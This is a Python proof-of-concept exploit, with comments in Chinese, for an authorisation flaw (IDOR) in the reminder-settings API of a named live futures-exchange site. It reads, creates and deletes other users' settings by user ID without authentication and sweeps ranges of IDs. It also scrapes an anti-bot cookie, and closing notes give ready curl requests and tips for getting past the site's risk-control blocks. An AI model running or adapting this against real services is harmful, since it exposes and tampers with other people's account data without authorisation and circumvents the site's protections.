#!/usr/bin/env python3
# AEGET 合约行情提醒配置 IDOR —— 无鉴权按路径 userId 直查（读/建/删）
# 用法：python3 aeget_reminder_idor.py --base https://aeget.com --uid 1
#       python3 aeget_reminder_idor.py --base https://aeget.com --self-test 888888
import argparse, hashlib, re, sys, time, uuid
import requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")

def base_headers():
    # 网关要求的业务头，缺 platform/tenantId 容易被前置网关拦
    return {
        "User-Agent": UA,
        "platform": "web",
        "version": "1.0.0",
        "lang": "en",
        "tenantId": "4",
        "asi-uuid": str(uuid.uuid4()),
        "Accept": "application/json, text/plain, */*",
    }

def get_anti_bot_cookie(s):
    """可选：GET /login 拿 fl_js_validator_xxx 反爬 cookie（实测不带也能打，带了更稳）"""
    try:
        r = s.get("https://aeget.com/login", headers={"User-Agent": UA}, timeout=15)
        m = re.search(r'document\.cookie\s*=\s*"(fl_js_validator_\d+=[^"]+)"', r.text)
        if m:
            k, v = m.group(1).split("=", 1)
            s.cookies.set(k, v.strip('"'))
            return k
    except Exception as e:
        print("[!] 取反爬 cookie 失败（继续）:", e)
    return None

def read_user(s, base, uid):
    url = f"{base}/futures/fapi/market/v1/public/event/reminder/settings/user/{uid}"
    r = s.get(url, headers=base_headers(), timeout=15)
    print(f"[GET ] user/{uid} -> {r.status_code} {r.text[:400]}")
    return r

def create(s, base, tenant_id, uid):
    url = f"{base}/futures/fapi/market/v1/public/event/reminder/settings/create"
    body = {"tenantId": tenant_id, "userId": uid,
            "openingReminderEnabled": True, "closingReminderEnabled": False,
            "openingReminderMinutes": 10, "closingReminderMinutes": 20}
    r = s.post(url, json=body, headers={**base_headers(), "Content-Type": "application/json"}, timeout=15)
    print(f"[POST] create user={uid} -> {r.status_code} {r.text[:300]}")
    return r

def delete(s, base, uid):
    url = f"{base}/futures/fapi/market/v1/public/event/reminder/settings/user/{uid}"
    r = s.delete(url, headers=base_headers(), timeout=15)
    print(f"[DEL ] user/{uid} -> {r.status_code} {r.text[:300]}")
    return r

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://aeget.com")
    ap.add_argument("--uid", type=int, help="读取的目标 userId")
    ap.add_argument("--sweep", help="区间遍历，如 1-15")
    ap.add_argument("--self-test", type=int, help="用该 userId 走 create->read->delete 闭环")
    ap.add_argument("--cookie", action="store_true", help="先取反爬 cookie")
    a = ap.parse_args()
    base = a.base.rstrip("/")

    s = requests.Session()
    if a.cookie:
        print("[i] 反爬 cookie:", get_anti_bot_cookie(s))

    if a.uid is not None:
        read_user(s, base, a.uid)

    if a.sweep:
        lo, hi = map(int, a.sweep.split("-"))
        hit = 0
        for uid in range(lo, hi + 1):
            r = read_user(s, base, uid)
            try:
                j = r.json()
                if j.get("code") == 0 and j.get("data"):
                    hit += 1
            except Exception:
                pass
            time.sleep(0.3)  # 控制速率，别把网关打急
        print(f"[=] {hit}/{hi-lo+1} 命中 code=0 且 data 非空")

    if a.self_test is not None:
        uid = a.self_test
        # 写操作只用自建 id，避免影响真实用户
        delete(s, base, uid)                 # 先清一次，保证幂等
        create(s, base, 5, uid)              # tenantId 用不存在的租户号也能建
        read_user(s, base, uid)              # 应能读到 id/createdTime
        delete(s, base, uid)
        read_user(s, base, uid)              # 应为 data:null

if __name__ == "__main__":
    main()

# ---------- 原始请求（curl 形式，最简可用版） ----------
# 1) 读
# curl -sS 'https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/1' \
#   -H 'platform: web' -H 'version: 1.0.0' -H 'lang: en' -H 'tenantId: 4' \
#   -H "asi-uuid: $(python3 -c 'import uuid;print(uuid.uuid4())')"
#
# 2) 建（userId 用不存在的号）
# curl -sS -X POST 'https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/create' \
#   -H 'Content-Type: application/json' -H 'platform: web' -H 'tenantId: 4' \
#   -d '{"tenantId":5,"userId":888888,"openingReminderEnabled":true,"closingReminderEnabled":false,"openingReminderMinutes":10,"closingReminderMinutes":20}'
#
# 3) 删
# curl -sS -X DELETE 'https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/888888' \
#   -H 'platform: web' -H 'tenantId: 4'
#
# 判据：
#   READ  : 200 {"code":0,"msg":"success","data":{...,"userId":<uid>,...}}
#   CREATE: 200 {"code":0,"msg":"success"}
#   DELETE: 200 {"code":0,"msg":"success"} 且随后 GET 为 data:null
# 失败排查：
#   403/风控页 -> GET /login 拿 fl_js_validator_269，带上 cookie 再试
#   4xx 且 body 提示缺参数 -> 补齐 platform/version/lang/tenantId/asi-uuid
#   code=-1 "未找到该记录" -> update/delete 的 userId 不存在，换号或先 create
